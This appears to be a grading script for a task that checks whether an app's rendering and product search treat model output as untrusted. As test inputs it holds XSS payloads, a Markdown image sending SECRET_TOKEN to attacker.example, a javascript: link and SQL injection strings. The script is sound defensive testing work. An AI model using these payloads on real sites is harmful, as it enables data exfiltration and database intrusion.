"""Passes only when model output is treated as untrusted for HTML and SQL sinks. Usage: python check.py [app_dir]"""

import importlib.util
import sys
from pathlib import Path

app_dir = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).parent
spec = importlib.util.spec_from_file_location("app", app_dir / "app.py")
app = importlib.util.module_from_spec(spec)
spec.loader.exec_module(app)

failures = []

html = app.render_answer_html('Hi <img src=x onerror="alert(1)"> <script>steal()</script>')
if "<script" in html.lower() or "onerror=" in html.lower().replace("&quot;", '"') and "<img" in html.lower():
    failures.append("raw HTML from model output is rendered (XSS)")

html = app.render_answer_html("Summary ![chart](https://attacker.example/log?d=SECRET_TOKEN)")
if "attacker.example" in html and "<img" in html.lower():
    failures.append("Markdown image to an untrusted domain is rendered (zero-click data exfiltration)")

html = app.render_answer_html("[click](javascript:alert(1))")
if "javascript:" in html.lower() and "<a" in html.lower():
    failures.append("javascript: URL rendered as a link")

html = app.render_answer_html("Use the **net** and a [guide](https://docs.example.org/rules).")
if "docs.example.org" not in html:
    failures.append("over-blocking: plain text/links to an allowlisted or safe https URL were removed entirely")

try:
    rows = app.search_products("' OR '1'='1")
    if len(rows) > 0:
        failures.append("SQL injection: tautology returned rows")
except Exception as e:  # noqa: BLE001
    failures.append(f"injection input crashed the query instead of being treated as data: {e!r}")

try:
    rows = app.search_products("x' UNION SELECT id, secret_cost FROM products --")
    if rows:
        failures.append("SQL injection: UNION exposed other columns")
except Exception as e:  # noqa: BLE001
    failures.append(f"injection input crashed the query instead of being treated as data: {e!r}")

if len(app.search_products("bat")) != 1:
    failures.append("legitimate search no longer works (expected 1 row for 'bat')")

for f in failures:
    print("FAIL", f)
print("PASS: output handled safely for HTML and SQL" if not failures else f"{len(failures)} check(s) failed")
sys.exit(1 if failures else 0)
